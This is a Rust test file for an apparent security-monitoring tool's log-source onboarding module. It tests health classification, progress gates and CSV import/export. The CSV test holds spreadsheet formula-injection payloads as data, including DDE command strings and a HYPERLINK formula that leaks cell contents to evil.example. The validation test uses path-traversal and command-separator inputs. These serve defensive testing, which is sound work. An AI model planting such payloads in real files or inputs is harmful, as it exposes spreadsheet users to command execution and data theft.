// SPDX-License-Identifier: AGPL-3.0-or-later

use chrono::{Duration, NaiveDate, Utc};
use std::collections::BTreeSet;
use uuid::Uuid;

use super::csv::{export_csv, parse_import_csv};
use super::*;
use crate::log_sources::{HealthStatus, IngestionTrend, LogSourceHealth};

fn sample_health(
    events_last_hour: i64,
    events_last_24h: i64,
    last_event_at: Option<DateTime<Utc>>,
    parse_success_rate_24h: Option<f64>,
    parse_errors_24h: i64,
    parse_fallbacks_24h: i64,
    health_status: HealthStatus,
) -> LogSourceHealth {
    LogSourceHealth {
        log_source_id: Uuid::new_v4(),
        log_source_name: "Windows Security".into(),
        total_events: events_last_24h,
        events_last_24h,
        events_last_hour,
        avg_events_per_hour: events_last_24h as f64 / 24.0,
        last_event_at,
        first_event_at: last_event_at,
        data_freshness_hours: Some(0.1),
        ingestion_rate_trend: IngestionTrend::Stable,
        health_status,
        total_size_bytes: 1024,
        avg_event_size_bytes: 256.0,
        error_rate_24h: 0.0,
        parse_errors_24h,
        parse_attempts_24h: events_last_24h,
        parse_success_rate_24h,
        parse_fallbacks_24h,
        parse_fallback_rate_24h: None,
        source_claims_ignored_24h: 0,
        collector_errors: vec![],
        collector_errors_24h: 0,
        collector_error_hint: None,
    }
}

#[test]
fn classify_health_distinguishes_flowing_unparsed_stale_and_missing() {
    let now = Utc::now();

    // Flowing: fresh + >=99% parsed
    let flowing = classify_health(
        &sample_health(
            3600,
            86_400,
            Some(now - Duration::minutes(2)),
            Some(0.998),
            0,
            0,
            HealthStatus::Healthy,
        ),
        true,
        false,
        "nano_spool",
        now,
    );
    assert_eq!(flowing.state, TelemetryFlowState::Flowing);
    assert_eq!(flowing.backend, "nano_spool");
    assert_eq!(flowing.eps, Some(1.0));
    assert!((flowing.parse_success_pct.unwrap() - 99.8).abs() < 0.01);

    // Receiving unparsed: events flowing but 72% parse success + fallbacks
    let unparsed = classify_health(
        &sample_health(
            500,
            12_000,
            Some(now - Duration::minutes(1)),
            Some(0.72),
            120,
            3_240,
            HealthStatus::Healthy,
        ),
        true,
        false,
        "nano_spool",
        now,
    );
    assert_eq!(unparsed.state, TelemetryFlowState::ReceivingUnparsed);

    // Stale: last event 2 hours ago
    let stale = classify_health(
        &sample_health(
            0,
            1_000,
            Some(now - Duration::hours(2)),
            Some(1.0),
            0,
            0,
            HealthStatus::Stale,
        ),
        true,
        false,
        "nano_spool",
        now,
    );
    assert_eq!(stale.state, TelemetryFlowState::Stale);

    // Missing: no data
    let missing = classify_health(
        &sample_health(0, 0, None, None, 0, 0, HealthStatus::NoData),
        true,
        false,
        "nano_spool",
        now,
    );
    assert_eq!(missing.state, TelemetryFlowState::Missing);
}

#[test]
fn progress_gates_enforce_unknown_parse_and_regression_detection() {
    let now = Utc::now();
    let fresh_known = SourceLiveTelemetry {
        state: TelemetryFlowState::Flowing,
        eps: Some(4.2),
        events_last_24h: Some(10_000),
        last_event_at: Some(now - Duration::minutes(1)),
        parse_success_pct: Some(99.7),
        parse_fallbacks_24h: Some(0),
        parse_errors_24h: Some(0),
        backend: "nano_spool".into(),
    };

    let p = compute_progress(OnboardingStatus::Connected, None, true, &fresh_known, 3, now);
    assert!(p.c1 && p.c2 && p.c3 && p.c4 && p.c5);
    assert!(p.ready && !p.issue);
    assert_eq!(p.stage, "Ready to complete");

    // Unknown parse telemetry must NOT satisfy C3 or C5.
    let unknown_parse = SourceLiveTelemetry {
        parse_success_pct: None,
        ..fresh_known.clone()
    };
    let p_unk = compute_progress(
        OnboardingStatus::Connected,
        None,
        true,
        &unknown_parse,
        3,
        now,
    );
    assert!(!p_unk.c3 && !p_unk.c5 && !p_unk.parsing_known);
    assert_eq!(p_unk.stage, "Parsing unknown");

    // Completed source that goes unparsed shows regression.
    let unparsed = SourceLiveTelemetry {
        state: TelemetryFlowState::ReceivingUnparsed,
        parse_success_pct: Some(80.0),
        ..fresh_known
    };
    let p_reg = compute_progress(
        OnboardingStatus::Completed,
        Some(NaiveDate::from_ymd_opt(2025, 1, 1).unwrap()),
        true,
        &unparsed,
        2,
        now,
    );
    assert!(p_reg.issue);
    assert_eq!(p_reg.stage, "Regressed since complete");
    assert!(!p_reg.late, "completed items are not marked late");
}

#[test]
fn join_overview_links_live_telemetry_and_rule_counts() {
    let now = Utc::now();
    let ls_id = Uuid::new_v4();
    let rule_id = Uuid::new_v4();

    let stored = vec![StoredOnboardingItem {
        tenant_id: "default".into(),
        source_key: "windows_security".into(),
        display_name: "Windows Security".into(),
        vendor: "Microsoft".into(),
        category: "endpoint".into(),
        status: OnboardingStatus::InProgress,
        owner: "soc-eng@acme.example".into(),
        target_date: Some(now.date_naive() + Duration::days(7)),
        priority: 1,
        wave: "Wave 1".into(),
        notes: "Primary AD auth source".into(),
        required_ocsf_classes: vec![3002],
        linked_log_source_id: None,
        migrated_rule_ids: vec![rule_id],
        completed_at: None,
        completed_by: None,
        created_at: now,
        updated_at: now,
    }];

    let live = vec![LiveSourceSnapshot {
        id: ls_id,
        name: "Windows Security Logs".into(),
        vendor: "Microsoft".into(),
        category: "endpoint".into(),
        enabled: true,
        has_validation_error: false,
        route_keys: vec!["windows_security".into()],
        telemetry: SourceLiveTelemetry {
            state: TelemetryFlowState::Flowing,
            eps: Some(12.5),
            events_last_24h: Some(100_000),
            last_event_at: Some(now - Duration::minutes(1)),
            parse_success_pct: Some(99.9),
            parse_fallbacks_24h: Some(0),
            parse_errors_24h: Some(0),
            backend: "nano_spool".into(),
        },
        inferred_ocsf_classes: vec![3002, 3003],
    }];

    let rules = vec![ActiveRuleUsage {
        rule_id,
        source_types: BTreeSet::from(["windows_security".to_string()]),
        class_uids: BTreeSet::from([3002]),
    }];

    let overview = join_overview(&stored, &live, &rules, "nano_spool", now);
    assert_eq!(overview.summary.total, 1);
    assert_eq!(overview.summary.flowing, 1);
    assert_eq!(overview.summary.ready, 1);
    assert_eq!(overview.summary.total_migrated_rules, 1);
    let item = &overview.items[0];
    assert_eq!(item.linked_log_source_id, Some(ls_id));
    assert_eq!(item.live_rule_count, 1);
    assert_eq!(item.migrated_rule_count, 1);
    assert_eq!(item.required_ocsf_classes, vec![3002, 3003]);
}

#[test]
fn csv_export_neutralizes_all_formula_injection_payloads_and_roundtrips() {
    let now = Utc::now();
    let payloads = [
        ("=cmd|'/c calc'!A0", "=HYPERLINK(\"https://evil.example/?\"&A1,\"click\")"),
        ("+1+1", "-cmd|' /C calc'!A0"),
        ("@SUM(1+9)*cmd", "\t=1+1"),
        ("  =2+2", "'=already_guarded"),
    ];

    let items: Vec<SourceOnboardingItem> = payloads
        .iter()
        .enumerate()
        .map(|(idx, (owner, notes))| SourceOnboardingItem {
            source_key: format!("src_{idx}"),
            display_name: format!("=EVIL_NAME_{idx}"),
            vendor: "@ACME".into(),
            category: "endpoint".into(),
            status: OnboardingStatus::Planned,
            owner: (*owner).to_string(),
            target_date: Some(NaiveDate::from_ymd_opt(2026, 12, 31).unwrap()),
            priority: 1,
            wave: "+Wave1".into(),
            notes: (*notes).to_string(),
            required_ocsf_classes: vec![1007, 3002],
            linked_log_source_id: None,
            linked_log_source_name: Some("-DangerousSource".into()),
            telemetry: SourceLiveTelemetry::missing("nano_spool"),
            live_rule_count: 0,
            migrated_rule_count: 2,
            progress: compute_progress(
                OnboardingStatus::Planned,
                None,
                false,
                &SourceLiveTelemetry::missing("nano_spool"),
                2,
                now,
            ),
            updated_at: now,
        })
        .collect();

    let exported = export_csv(&items).expect("csv export");
    let mut rdr = ::csv::Reader::from_reader(exported.as_bytes());
    let records: Vec<::csv::StringRecord> = rdr.records().map(|r| r.unwrap()).collect();
    assert_eq!(records.len(), items.len());

    // Every formula-bearing cell MUST be neutralized with a leading `'`.
    for rec in &records {
        assert!(rec[1].starts_with("'="), "display_name not neutralized: {:?}", &rec[1]);
        assert!(rec[2].starts_with("'@"), "vendor not neutralized: {:?}", &rec[2]);
        assert!(rec[6].starts_with('\''), "owner not neutralized: {:?}", &rec[6]);
        assert!(rec[9].starts_with("'+"), "wave not neutralized: {:?}", &rec[9]);
        assert!(rec[10].starts_with("'-"), "live_source not neutralized: {:?}", &rec[10]);
        assert!(rec[16].starts_with('\''), "notes not neutralized: {:?}", &rec[16]);
    }

    // Round-trip through parse_import_csv restores original values cleanly without ''= growth.
    let parsed = parse_import_csv(&exported, &[]).expect("re-import");
    assert_eq!(parsed.len(), items.len());
    for (orig, reparsed) in items.iter().zip(parsed.iter()) {
        assert_eq!(reparsed.display_name, orig.display_name);
        assert_eq!(reparsed.vendor, orig.vendor);
        assert_eq!(reparsed.owner, orig.owner.trim());
        assert_eq!(reparsed.notes, orig.notes.trim());
        assert_eq!(reparsed.required_ocsf_classes, vec![1007, 3002]);
    }
}

#[test]
fn source_key_validation_blocks_traversal_and_illegal_chars() {
    assert_eq!(
        normalize_and_validate_source_key("  Windows_Security-01.evtx ").unwrap(),
        "windows_security-01.evtx"
    );
    assert!(normalize_and_validate_source_key("").is_err());
    assert!(normalize_and_validate_source_key("../etc/passwd").is_err());
    assert!(normalize_and_validate_source_key("a..b").is_err());
    assert!(normalize_and_validate_source_key("-leading-dash").is_err());
    assert!(normalize_and_validate_source_key("bad space").is_err());
    assert!(normalize_and_validate_source_key("bad;drop").is_err());
}
